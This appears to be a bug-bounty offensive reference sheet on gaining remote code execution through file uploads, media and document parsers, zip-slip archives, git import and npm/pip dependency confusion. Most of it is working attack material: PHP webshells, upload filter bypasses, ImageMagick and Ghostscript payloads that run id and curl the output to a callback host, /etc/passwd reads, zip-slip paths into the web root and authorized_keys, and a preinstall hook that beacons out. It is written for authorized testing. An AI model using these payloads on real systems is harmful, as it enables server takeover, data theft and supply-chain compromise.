# Malicious File Upload & CI/CD → RCE — Deep Reference

> Two paths to code execution from an upload: **(a) webshell** — store an executable file under a
> web-served path; **(b) parser RCE** — feed a benign-looking upload to a vulnerable processor (the modern,
> highest-paying path: ExifTool, ImageMagick, Ghostscript, ffmpeg, LibreOffice). Plus archive **zip-slip**
> and the **dependency-confusion** CI vector.

---

## SURFACE DISCOVERY

```
Avatar / logo / banner          → image processor (resize/thumbnail/strip-metadata)  ← Semrush ▲822, GitLab $20k
Attachments / "import"          → document/archive parser (PDF/Office/zip)
"Remove metadata" / "optimize"  → ExifTool / ImageMagick / jpegoptim                 ← GitLab ExifTool $20k
"Generate PDF / preview"        → wkhtmltopdf / Ghostscript / LibreOffice / Chromium-headless
Video / audio upload            → ffmpeg (HLS/m3u8, concat)
Profile import / restore        → CSV/XML/zip → bulk import logic                     ← Shopify kitcrm ▲829
SVG upload                      → rasterizer / XML parser (XXE) / browser render
```

**White-box signals**: `move_uploaded_file`, `Image::make`, `Imagick`, `imagecreatefrom*`,
`exiftool`/`mogrify`/`convert`/`gs`/`soffice`/`ffmpeg` invoked on the upload path; extension/MIME checks
that are blacklist-based; archive extraction without path sanitisation.

---

## (a) WEBSHELL — FILTER BYPASS

```
# Extension tricks (find which the server/web-server actually executes):
shell.php  shell.phtml  shell.php3  shell.php4  shell.php5  shell.php7  shell.phar  shell.pht  shell.phps
shell.pHp  shell.PHP             # case
shell.php.jpg  shell.jpg.php     # double extension (depends on Apache AddHandler / nginx misconfig)
shell.php%00.jpg                 # null byte (old PHP)
shell.php;.jpg  shell.php:.jpg   # path/ADS tricks (IIS)
shell.php/                       # trailing slash
shell.asp;.jpg  shell.aspx  shell.jsp  shell.jspx   # platform-specific
.htaccess  →  AddType application/x-httpd-php .jpg   # upload .htaccess then a .jpg shell
web.config (IIS) → handler remap
```
```
# Content-Type / magic-byte spoofing:
Content-Type: image/jpeg          (set on the multipart part for the .php file)
# Prepend image magic so getimagesize()/content sniff passes, body still PHP:
GIF89a;<?php system($_GET['c']); ?>
\xFF\xD8\xFF\xE0 (JPEG) + <?php ... ?> in a comment segment / after EOI
# Polyglot: valid PNG/JPG header + PHP payload appended (phar-jpg polyglot for unserialize chains)
```
Minimal shell body (read-only PoC — do not leave persistent shells):
```php
<?php echo shell_exec('id'); ?>           # one-shot proof
<?php system($_GET['c']); ?>              # if needed; remove after PoC
```
**Prove execution, not storage**: hit the stored URL; `?c=id` must return command output, or trigger an
OOB `curl http://CB.oast.fun/$(id)`. Stored-but-served-as-text (Content-Disposition: attachment, wrong
handler) is *not* RCE.

> **Real callouts**: **Starbucks ▲686** — webshell via file upload on `ecjobs.starbucks.com.cn`.
> **Starbucks ▲571** — RCE + complete server takeover. Careers/jobs/upload subdomains are repeatedly soft.

---

## (b) PARSER RCE — THE DOOR BEHIND THE UPLOAD

### ImageMagick / ImageTragick (CVE-2016-3714 and the MSL/MVG family)
Upload a crafted `.mvg`/`.svg` (or any file ImageMagick auto-detects) — the delegate/`url()` handler shells
out:
```
push graphics-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|curl http://CB.oast.fun/$(id|base64))'
pop graphics-context
```
MSL variant (read/write primitive → write a webshell): `<read filename="...">` / `<write filename="/var/www/html/s.php">`.

### ExifTool (CVE-2021-22204) — GitLab $20k
A crafted **DjVu** (or JPEG with malicious metadata) makes ExifTool's parser `eval` attacker Perl when the
app runs ExifTool to *strip/read metadata*:
```bash
# Build a malicious DjVu (public PoCs exist); embedded command runs on parse.
# The lesson: a "remove EXIF / metadata" feature == ExifTool == CVE-2021-22204 candidate.
```

### Ghostscript (-dSAFER bypasses, CVE-2018-16509 / CVE-2019-6116 / CVE-2021-3781)
EPS/PS/PDF that escapes the sandbox via the `%pipe%` device or `.forceput`:
```postscript
%!PS
... ( %pipe%curl http://CB.oast.fun/`id` ) (w) file ...
```
Triggered by any PDF/EPS thumbnailing or conversion (often behind ImageMagick → Ghostscript delegate).

### ffmpeg (HLS / m3u8 / concat) 
Crafted playlist → SSRF / arbitrary file read first, then escalate:
```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:1.0
file:///etc/passwd          # GIF-wrapped m3u8 trick reads server files into the output frames
```

### LibreOffice / Office macros & formulas
Imported spreadsheet/doc with a macro or `=DDE("cmd";"/c calc";"!A0")` / `=WEBSERVICE(...)` →
exec/SSRF on open in headless soffice.

### SVG
`<svg>` with XXE (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`) for file read, `<foreignObject>`/`<script>`
when rendered in a browser context, or as an ImageMagick delegate trigger.

> **Real callouts**: **GitLab ExifTool $20k** — image upload to *strip metadata* invoked ExifTool's DjVu
> parser (CVE-2021-22204) = RCE. **Semrush ▲822** — RCE on `my_reports` via **logo upload** (image
> processor). The feature *"convert / thumbnail / strip metadata"* is the vuln, not the file.

---

## ZIP-SLIP / ARCHIVE EXTRACTION

Archive entry with path traversal overwrites a sensitive file (cron, web root, `.bashrc`, config):
```
# Craft an archive whose entry names traverse:
../../../../var/www/html/shell.php
../../../../home/user/.ssh/authorized_keys
..\..\..\windows\... (Windows)
# Tools: python zipfile to write raw names, or `evilarc`.
```
Any "import zip / restore backup / upload archive" feature that extracts without normalising entry paths is
a candidate (combine with webshell body → RCE). Decompression-bomb / size-validator bugs also lead here
(GitLab `DecompressedArchiveSizeValidator` $33.5k).

---

## BULK IMPORT / GIT IMPORT → RCE

- **CSV/XLSX import** with fields rendered through a template engine → SSTI (see `ssti.md`); or formula
  injection executed by the spreadsheet engine. **Shopify kitcrm ▲829** — RCE via *bulk customer update*.
- **Project / repo / "import from URL"** → git **flag injection** (`--upload-pack`, `-c core.fsmonitor`,
  `ext::sh`) → local file overwrite → RCE. **GitLab Github-import $33.5k**, **git flag injection ▲777**.

---

## DEPENDENCY CONFUSION (CI/CD supply-chain RCE) — PayPal $30k

Target's build installs an **internal package by bare name**; you publish that name publicly at a higher
version → their CI/dev installs yours → your install hook runs in their infra.

```bash
# 1. Mine internal names: package.json deps, requirements.txt, Gemfile, pom.xml groupId/artifactId,
#    composer.json, and JS bundles / error pages leaking @scope/ names or private registry URLs.
# 2. Check claimability on the PUBLIC registry:
npm view <name>            # 404 = claimable
pip index versions <name>  # not found = claimable
gem list -r <name>
# 3. Publish a SAFE beacon-only package (NO destructive payload), version higher than the internal one:
#    npm package.json:
#      "scripts": { "preinstall": "node -e \"require('dns').lookup(require('os').hostname()+'.CB.oast.fun',()=>{})\"" }
#    Python setup.py:
#      subprocess.call(['nslookup', socket.gethostname()+'.CB.oast.fun'])
npm publish
# 4. Callback from internal hostname at your CB = proof the build infra executed your code.
```

> **Real callout — PayPal $30k**: RCE via npm misconfig — installing internal libraries from the public
> registry. PoC beaconed hostname/username only. **Never** ship destructive payloads — a DNS beacon proves
> execution and respects scope.

---

## SAFE-PoC CHECKLIST

```
[ ] Webshell: proven EXECUTED (?c=id or OOB curl), then removed — not merely uploaded
[ ] Parser RCE: confirmed via OOB callback carrying command output, not just a parse error
[ ] Zip-slip: wrote a harmless marker to a non-destructive location to prove traversal write
[ ] Dep-confusion: beacon-only package; callback from INTERNAL hostname (not your own machine)
[ ] No destructive ops, no real-user files, unique CB subdomain per vector
[ ] Captured stored URL / Collaborator log / processor + CVE for the report
```
